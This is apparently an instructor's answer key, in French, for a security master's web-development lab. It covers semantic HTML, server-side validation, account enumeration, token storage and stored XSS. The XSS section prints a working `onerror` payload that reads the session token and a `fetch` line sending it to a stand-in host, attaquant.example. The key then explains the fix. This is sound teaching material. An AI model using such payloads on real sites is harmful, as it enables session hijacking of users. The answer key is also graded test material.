# Solutions — Questions théoriques (Séances 3 et 4)

TP « HTML5, CSS3, JavaScript et l'API » — Master sécurité.
Ce fichier ne contient que les **réponses aux questions théoriques**. Les étapes
pratiques (coller du code, tester curl, etc.) sont à réaliser séparément.

---

## Partie 1 — Le site en HTML5 et CSS3 (séance 3)

### Étape 1 — La structure commune

**Question : L'affichage n'a presque pas changé depuis la séance 1. À qui servent `<header>`, `<nav>` et `<main>` ?**

Ces balises ne modifient pas l'apparence par défaut : ce sont des **balises
sémantiques**. Elles servent à :

- **`<header>`** — identifier l'en-tête d'une page ou d'une section (logo, titre,
  navigation). Elle crée un repère (rôle implicite `banner`) exploité par les
  lecteurs d'écran, les moteurs de recherche et les outils d'accessibilité.
- **`<nav>`** — délimiter un ensemble de liens de navigation principaux
  (rôle implicite `navigation`). Les technologies d'assistance proposent un
  raccourci pour sauter directement au menu ; utile aussi pour le SEO.
- **`<main>`** — identifier le **contenu principal unique** de la page, hors
  en-tête / pied / navigation (rôle implicite `main`). Il ne doit y en avoir
  qu'un seul par page. Les lecteurs d'écran peuvent sauter directement au contenu.

En résumé : ces balises apportent une **structure sémantique** comprise par le
navigateur, l'accessibilité (lecteurs d'écran, navigation clavier) et le SEO —
même si, sans CSS, rien ne change visuellement.

---

### Étape 2 — Les formulaires

**Question 1 : Parcourez le formulaire au clavier seul : la touche Tab passe-t-elle d'un champ à l'autre dans l'ordre ?**

Oui. Les éléments **nativement focusables** (`<input>`, `<select>`, `<textarea>`,
`<button>`, liens) sont parcourus par Tab **dans l'ordre du DOM**. Comme chaque
`<label for="...">` est correctement associé à son champ via l'attribut `for`,
le focus arrive sur le bon champ dans l'ordre logique. C'est un point
d'accessibilité : il ne faut pas casser cet ordre avec des `tabindex` positifs.

**Question 2 : Tapez 25 dans la note : que fait le navigateur ? Inspectez le champ, supprimez l'attribut `max` et retapez 25. Et maintenant ?**

- **Avec `max="20"`** : le navigateur **bloque la soumission** du formulaire et
  affiche un message de validation natif (« Value must be less than or equal to
  20 »). Le champ est marqué `:invalid`.
- **Sans `max`** : la validation côté client **passe** (plus de contrainte
  haute). Le formulaire est envoyé et c'est **l'API** qui doit refuser
  (réponse 400).

Leçon : la validation HTML (`required`, `min`, `max`, `type`) est une
**commodité côté client**, facilement contournable (inspecteur, curl,
désactivation JS). **La vraie validation doit être côté serveur.**

**Question 3 : Relancez votre curl de la séance 2 (étape 4.3) avec `"valeur":25`. Qui refuse vraiment ?**

C'est **l'API (le serveur)** qui refuse, avec un code **400** et un corps JSON
détaillant le champ fautif (par ex. `{ "message": "...", "champs": { "valeur": "..." } }`).
Le navigateur n'intervient pas car curl ne fait aucune validation HTML.

**Conclusion (rubrique Validation de `SECURITE.md`) :** la validation HTML5 est
une aide à l'utilisateur, **pas une sécurité**. Un attaquant peut envoyer
n'importe quoi (curl, Postman, inspecteur). La **validation faisant autorité
est celle du serveur**, qui doit revérifier chaque champ (type, bornes, format)
et répondre 400 avec le détail.

---

## Partie 2 — Le site parle à l'API (séance 4)

### Étape 4 — Le fichier `api.js`

**Question 1 : Retrouvez dans `appeler` chacune des options de votre curl de la séance 2 : `-X`, `-H`, `-d`.**

| Option curl | Équivalent dans `appeler` |
|---|---|
| `-X POST` (méthode) | `options.method = methode` (paramètre `methode`, défaut `"GET"`) |
| `-H "Authorization: Bearer ..."` | `options.headers.Authorization = 'Bearer ${jeton()}'` |
| `-H "Content-Type: application/json"` | `options.headers["Content-Type"] = "application/json"` |
| `-d '{...}'` (corps) | `options.body = JSON.stringify(corps)` |

**Question 2 : Pourquoi `JSON.stringify` ? Que se passerait-il si l'on passait l'objet directement à `body` ?**

`fetch` attend que `body` soit une chaîne, un `Blob`, un `BufferSource`, un
`FormData`, un `URLSearchParams` ou un `ReadableStream`. Si on passe un **objet
JavaScript** directement, il est converti implicitement en chaîne via
`String(objet)`, ce qui donne `"[object Object]"`. Le serveur reçoit alors un
corps invalide (pas du JSON) et répond une erreur (souvent 400 « JSON
invalide »). `JSON.stringify` sérialise correctement l'objet en JSON, ce que
l'API attend (avec l'en-tête `Content-Type: application/json`).

---

### Étape 5 — La connexion

**Question : Essayez un mauvais mot de passe : le message affiché est-il le même que pour un e-mail inconnu ?**

**Oui, idéalement le même** (par ex. « Identifiants incorrects »). C'est une
bonne pratique de sécurité : **ne pas révéler** si l'e-mail existe ou non.
Sinon, un attaquant peut **énumérer les comptes** (savoir quels e-mails sont
enregistrés) en comparant les messages. Si l'API renvoie des messages différents
(« e-mail inconnu » vs « mot de passe incorrect »), c'est une **fuite
d'information** à signaler dans `SECURITE.md`.

---

### Étape 6 — Afficher les notes et la moyenne

**Question : Dans la Console, tapez `sessionStorage.getItem("jeton")`. N'importe quel script de la page peut-il en faire autant ?**

**Oui.** `sessionStorage` (comme `localStorage` et les cookies non-`HttpOnly`)
est **accessible à tout script exécuté dans la page**, y compris un script
injecté par une faille **XSS**. C'est précisément le vecteur de l'attaque de
l'étape 8 : un commentaire malveillant contenant `<img onerror="...">` s'exécute
dans le navigateur de la victime et peut lire `sessionStorage.getItem("jeton")`
puis l'exfiltrer.

**Conséquence :** stocker un jeton dans `sessionStorage`/`localStorage` est
vulnérable au XSS. Alternatives plus sûres : cookie `HttpOnly` + `Secure` +
`SameSite` (inaccessible au JS), ou stockage en mémoire + refresh token en
cookie `HttpOnly`. La vraie défense reste cependant de **corriger le XSS**
(échappement).

---

### Étape 7 — La saisie enseignant

**Question : Retirez un instant le `Number()` de `valeur` : quel code renvoie l'API, et que contient `champs` ?**

Sans `Number()`, `valeur` est envoyée comme **chaîne** (`"15"`). L'API, qui
attend un **nombre**, répond **400** avec un corps du type :

```json
{
  "message": "Données invalides",
  "champs": { "valeur": "doit être un nombre" }
}
```

(Le libellé exact dépend du contrat d'API.) `err.champs` contient donc l'objet
des erreurs par champ, et `saisie.js` doit les afficher. Cela illustre encore :
**un formulaire ne donne que du texte**, il faut convertir explicitement
(`Number()`) et le **serveur doit revalider le type**.

---

### Étape 8 — Attaquer, puis corriger (XSS)

**Question 1 : Que se passe-t-il ? Qui est la victime : l'enseignant qui écrit, ou l'étudiant qui lit ? Un vrai attaquant enverrait le jeton à son propre serveur au lieu de l'afficher.**

En publiant le commentaire, l'enseignant **stocke** la charge XSS dans la base
via l'API. Elle ne s'exécute **pas** chez l'enseignant au moment de l'écriture
(sauf si l'interface réaffichait le commentaire avec `innerHTML`). Elle
s'exécute **chez l'étudiant** qui ouvre `mes-notes.html` : le navigateur
interprète `<img src=x onerror="...">`, déclenche `alert(...)` et **vole le
jeton de l'étudiant** dans `sessionStorage`.

**La victime est donc l'étudiant qui lit** (et tout utilisateur qui consulte les
notes), pas l'enseignant qui écrit. C'est un **XSS stocké (persistant)** : la
charge est enregistrée côté serveur et servie à tous les lecteurs.

Un vrai attaquant remplacerait `alert(...)` par
`fetch("https://attaquant.example/?j="+sessionStorage.getItem("jeton"))` pour
**exfiltrer** le jeton et usurper la session de la victime.

**Question 4 : L'API a accepté ce commentaire sans broncher. Aurait-elle dû le refuser ? Où doit se faire la protection ?**

L'API **n'a pas à refuser** le texte : le commentaire est une donnée légitime ;
on ne peut pas (et ne doit pas) interdire les `<` et `>` dans un commentaire (ce
serait une validation trop stricte et fragile). La protection **ne se fait pas
en filtrant l'entrée côté serveur**, mais à **deux niveaux complémentaires** :

1. **À l'affichage (côté client) — la correction principale** : **échapper** les
   données au moment de l'insertion dans le DOM, c'est-à-dire utiliser
   `textContent` (ou `createElement`) au lieu de `innerHTML`. Le navigateur
   traite alors le texte comme du **texte**, pas comme du HTML : `<img ...>`
   s'affiche littéralement.
2. **Côté serveur (défense en profondeur)** : poser un en-tête **CSP**
   (`Content-Security-Policy`) interdisant les scripts inline et les sources
   non approuvées, ce qui limiterait l'impact même en cas d'oubli. On peut aussi
   **assainir** (sanitize) le HTML si l'on veut autoriser un sous-ensemble de
   balises, mais ce n'est pas le cas ici.

**Principe :** on valide/normalise les **entrées** pour la cohérence, et on
**échappe systématiquement les sorties** selon leur contexte (HTML, attribut,
JS, URL). Règle d'or : **ne jamais injecter de donnée non fiable via
`innerHTML`.**

**Question 5 : Dans `SECURITE.md`, rubrique XSS : la charge utilisée, la victime, ce qui a été volé, la correction et le commit qui corrige.**

- **Charge** : `<img src=x onerror="alert('Jeton volé : ' + sessionStorage.getItem('jeton'))">`
- **Type** : XSS **stocké** (persistant), via le champ `commentaire` d'une note.
- **Victime** : tout utilisateur consultant `mes-notes.html` (étudiant), pas
  l'auteur.
- **Volé** : le **jeton de session** (`sessionStorage["jeton"]`), permettant
  l'usurpation de session.
- **Correction** : remplacement de `innerHTML` par `createElement` +
  `textContent` dans `notes.js` (et tous les autres `innerHTML` du dossier).
- **Commit** : hash du commit `Séances 3 et 4 : site responsive branché sur
  l'API, XSS corrigée` (à reporter après `git commit`).

---

### Étape 9 — Le livrable

**Vérification : aucun jeton ni mot de passe écrit dans le code.**

Rechercher dans tout le dépôt (`Ctrl+Maj+F`) les mots `jeton`, `password`,
`motDePasse`, `Bearer`, `token` : aucun ne doit contenir de **valeur réelle**
en dur. Les jetons ne doivent exister qu'en `sessionStorage` à l'exécution.

